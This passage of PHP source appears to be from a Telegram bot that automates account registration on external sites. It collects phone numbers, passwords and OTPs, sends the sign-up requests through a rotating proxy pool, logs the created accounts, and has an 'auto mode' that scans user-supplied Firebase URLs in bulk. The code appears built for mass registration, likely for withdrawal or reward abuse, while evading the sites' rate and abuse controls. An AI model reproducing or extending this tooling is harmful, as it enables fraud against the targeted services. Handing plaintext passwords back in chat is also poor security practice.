            ['💳', null], [" AUTO MODE WITHDRAW PASSWORD BHEJEIN — ISME @ HONA ZAROORI HAI{$wdHint}:", null],
        ], cancelKeyboard());
        return;
    }

    if ($step === 'awaiting_auto_withdraw_password') {
        $accPass = $state['auto_account_password'] ?? '';
        $savedWd = $state['saved_withdraw_password'] ?? getUserPasswords($uid)['withdraw_password'];
        $isSkip = in_array(mb_strtoupper($text, 'UTF-8'), ['SKIP', 'SAME', 'KEEP', 'DEFAULT'], true) || $text === math_font('SKIP');
        if ($isSkip) {
            if (!isValidWithdrawPassword($savedWd)) {
                send_premium($chat_id, [['❌', null], [' SAVED WITHDRAW PASSWORD VALID NAHI HAI (@ ZAROORI HAI). NAYA WITHDRAW PASSWORD BHEJEIN:', null]], cancelKeyboard());
                return;
            }
            $wdPass = $savedWd;
        } else {
            if (!isValidWithdrawPassword($text)) {
                send_premium($chat_id, [['❌', null], [' WITHDRAW PASSWORD ME @ HONA ZAROORI HAI (EXAMPLE: Imran@123). DUBARA BHEJEIN:', null]], cancelKeyboard());
                return;
            }
            $wdPass = $text;
        }
        saveUserPasswords($uid, $accPass, $wdPass);
        setState($uid, [
            'step' => 'awaiting_fb_url',
            'site' => $siteKey,
            'auto_account_password' => $accPass,
            'auto_withdraw_password' => $wdPass,
        ]);
        send_premium($chat_id, [
            ['✅', null], [" ACCOUNT PASS: ", null], [$accPass, null, 'code'], ["\n", null],
            ['💳', null], [" WITHDRAW PASS: ", null], [$wdPass, null, 'code'], ["\n\n", null],
            ['⚡', null], [" AUTO MODE (" . strtoupper($siteKey) . ")\n\n", null],
            ['🔗', null], [" PASTE FIREBASE URL(S) OR SEND .TXT FILE:", null],
        ], cancelKeyboard());
        return;
    }

    if ($step === 'awaiting_phone') {
        $phone = cleanPhone($text);
        if (!$phone) {
            send_premium($chat_id, [['❌', null], [' INVALID PHONE NUMBER. ENTER 10-DIGIT NUMBER:', null]], cancelKeyboard());
            return;
        }
        if (isPhoneRegistered($uid, $phone)) {
            send_premium($chat_id, [
                ['⚠️', null], [' ALREADY REGISTERED: ', null], [$phone, null, 'code'],
                ["\n\n", null], ['📱', null], [' ENTER ANOTHER 10-DIGIT PHONE NUMBER:', null],
            ], cancelKeyboard());
            return;
        }
        $savedPass = getUserPasswords($uid);
        setState($uid, [
            'step'=>'awaiting_create_account_password',
            'site'=>$siteKey,
            'phone'=>$phone,
            'saved_account_password'=>$savedPass['account_password'],
            'saved_withdraw_password'=>$savedPass['withdraw_password'],
        ]);
        $accHint = $savedPass['account_password'] !== '' ? (" (SAVED: " . $savedPass['account_password'] . " — USE KE LIYE " . math_font('SKIP') . " LIKHEIN)") : "";
        send_premium($chat_id, [
            ['📱', null], [" PHONE: ", null], [$phone, null, 'code'], ["\n\n", null],
            ['🔑', null], [" ACCOUNT PASSWORD BHEJEIN{$accHint}:", null],
        ], cancelKeyboard());
        return;
    }

    if ($step === 'awaiting_create_account_password') {
        $phone = $state['phone'];
        $savedAcc = $state['saved_account_password'] ?? getUserPasswords($uid)['account_password'];
        $savedWd  = $state['saved_withdraw_password'] ?? getUserPasswords($uid)['withdraw_password'];
        $isSkip = in_array(mb_strtoupper($text, 'UTF-8'), ['SKIP', 'SAME', 'KEEP', 'DEFAULT'], true) || $text === math_font('SKIP');
        if ($isSkip) {
            if ($savedAcc === '') {
                send_premium($chat_id, [['❌', null], [' NO SAVED ACCOUNT PASSWORD FOUND. ENTER ACCOUNT PASSWORD:', null]], cancelKeyboard());
                return;
            }
            $accPass = $savedAcc;
        } else {
            if (strlen($text) < 4) {
                send_premium($chat_id, [['❌', null], [' PASSWORD MINIMUM 4 CHARACTERS KA HONA CHAHIYE. DUBARA BHEJEIN:', null]], cancelKeyboard());
                return;
            }
            $accPass = $text;
        }
        setState($uid, [
            'step'=>'awaiting_create_withdraw_password',
            'site'=>$siteKey,
            'phone'=>$phone,
            'create_account_password'=>$accPass,
            'saved_withdraw_password'=>$savedWd,
        ]);
        $wdHint = isValidWithdrawPassword($savedWd) ? (" (SAVED: " . $savedWd . " — USE KE LIYE " . math_font('SKIP') . " LIKHEIN)") : " (EXAMPLE: Imran@123)";
        send_premium($chat_id, [
            ['✅', null], [" ACCOUNT PASSWORD: ", null], [$accPass, null, 'code'], ["\n\n", null],
            ['💳', null], [" WITHDRAW PASSWORD BHEJEIN — ISME @ HONA ZAROORI HAI{$wdHint}:", null],
        ], cancelKeyboard());
        return;
    }

    if ($step === 'awaiting_create_withdraw_password') {
        $phone = $state['phone'];
        $accPass = $state['create_account_password'] ?? '';
        $savedWd = $state['saved_withdraw_password'] ?? getUserPasswords($uid)['withdraw_password'];
        $isSkip = in_array(mb_strtoupper($text, 'UTF-8'), ['SKIP', 'SAME', 'KEEP', 'DEFAULT'], true) || $text === math_font('SKIP');
        if ($isSkip) {
            if (!isValidWithdrawPassword($savedWd)) {
                send_premium($chat_id, [['❌', null], [' SAVED WITHDRAW PASSWORD VALID NAHI HAI (@ ZAROORI HAI). NAYA WITHDRAW PASSWORD BHEJEIN:', null]], cancelKeyboard());
                return;
            }
            $wdPass = $savedWd;
        } else {
            if (!isValidWithdrawPassword($text)) {
                send_premium($chat_id, [['❌', null], [' WITHDRAW PASSWORD ME @ HONA ZAROORI HAI (EXAMPLE: Imran@123). DUBARA BHEJEIN:', null]], cancelKeyboard());
                return;
            }
            $wdPass = $text;
        }
        saveUserPasswords($uid, $accPass, $wdPass);

        $px = getNextProxyFromPool();
        $pxLabel = formatProxyLabelForLog($px);
        $ch = buildSendOtpHandle($phone, $px, 'registration', $siteKey);
        $r = curl_exec($ch);
        $code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        $j = json_decode($r, true);

        if ($code >= 200 && $code < 300 && (!empty($j['success']) || (!empty($j['status']) && in_array(strtolower((string)$j['status']), ['success', 'ok', 'true', '1', 'sent'])) || (stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'otp') !== false && stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'fail') === false))) {
            setState($uid, [
                'step'=>'awaiting_otp',
                'site'=>$siteKey,
                'phone'=>$phone,
                'create_account_password'=>$accPass,
                'create_withdraw_password'=>$wdPass,
                'proxy'=>$px,
            ]);
            send_premium($chat_id, [
                ['✅', null], [" OTP SENT TO ", null], [$phone, null, 'code'],
                ["\n", null], ['🔑', null], [" ACCOUNT PASS: ", null], [$accPass, null, 'code'],
                ["\n", null], ['💳', null], [" WITHDRAW PASS: ", null], [$wdPass, null, 'code'],
                ["\n\n", null], ['🔢', null], [" ENTER 4-6 DIGIT OTP:", null],
            ], cancelKeyboard());
        } else {
            clearState($uid);
            send_premium($chat_id, [
                ['❌', null], [' OTP SEND FAILED: ', null],
                [$j['message'] ?? $j['msg'] ?? ('HTTP ' . $code), null],
            ], mainMenuKeyboard($uid));
        }
        return;
    }

    if ($step === 'awaiting_otp') {
        $otp = preg_replace('/\D/', '', $text);
        if (strlen($otp) < 4 || strlen($otp) > 6) {
            send_premium($chat_id, [['❌', null], [' INVALID OTP. ENTER 4-6 DIGITS:', null]], cancelKeyboard());
            return;
        }
        $phone = $state['phone'];
        $accPass = $state['create_account_password'] ?? getUserPasswords($uid)['account_password'];
        $wdPass  = $state['create_withdraw_password'] ?? getUserPasswords($uid)['withdraw_password'];
        $px = $state['proxy'] ?? getNextProxyFromPool();
        $pxLabel = formatProxyLabelForLog($px);
        $ch = buildRegisterHandle($phone, $otp, $accPass, $px, $siteKey);
        $r = curl_exec($ch);
        $code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        $j = json_decode($r, true);
        $userId = $j['data']['userid'] ?? $j['data']['user_id'] ?? $j['userid'] ?? null;
        $regOk = ($code >= 200 && $code < 300) && (!empty($userId) || !empty($j['success']) || (!empty($j['status']) && in_array(strtolower((string)$j['status']), ['success', 'ok', 'true', '1'])));

        clearState($uid);
        if ($regOk) {
            $finalUserId = $userId ?: (strtoupper($siteKey) . '_' . $phone);
            saveAccount($uid, $phone, $finalUserId, $siteKey);
            logAccount($phone, $finalUserId, $uid, $accPass, $pxLabel, $siteKey);
            send_premium($chat_id, [
                ['🎉', null], [" ACCOUNT CREATED (" . strtoupper($siteKey) . ")\n", null],
                ["━━━━━━━━━━━━━━━━━━\n", null],
                ['📱', null], [" PHONE: ", null], [$phone, null, 'code'], ["\n", null],
                ['🔑', null], [" ACCOUNT PASS: ", null], [$accPass, null, 'code'], ["\n", null],
                ['💳', null], [" WITHDRAW PASS: ", null], [$wdPass, null, 'code'], ["\n", null],
                ['🆔', null], [" USER ID: ", null], [$finalUserId, null, 'code'], ["\n", null],
                ["━━━━━━━━━━━━━━━━━━", null],
            ], mainMenuKeyboard($uid));
        } else {
            send_premium($chat_id, [
                ['❌', null], [' REGISTRATION FAILED: ', null],
                [$j['message'] ?? $j['msg'] ?? ('HTTP ' . $code), null],
            ], mainMenuKeyboard($uid));
        }
        return;
    }

    if ($step === 'awaiting_fb_url') {
        $valid_urls = extractFirebaseUrlsFromText($text);
        if (empty($valid_urls)) {
            send_premium($chat_id, [['❌', null], [' INVALID FIREBASE URL. SEND FIREBASE URL OR .TXT FILE:', null]], cancelKeyboard());
            return;
        }
        $accPass = $state['auto_account_password'] ?? getUserPasswords($uid)['account_password'];
        $wdPass  = $state['auto_withdraw_password'] ?? getUserPasswords($uid)['withdraw_password'];
        clearState($uid);
        $scan = send_premium($chat_id, [
            ['🔍', null], [" FAST SCANNING " . count($valid_urls) . " FIREBASE URLS...\n\n", null],
            ["📌 URL: 0/" . count($valid_urls) . " | ⏱ 0s\n", null]
        ]);
        $scan_msg_id = $scan['result']['message_id'] ?? null;
        runAutoFlow($uid, $chat_id, $valid_urls, $scan_msg_id, $accPass, $wdPass, $siteKey);
    }
}
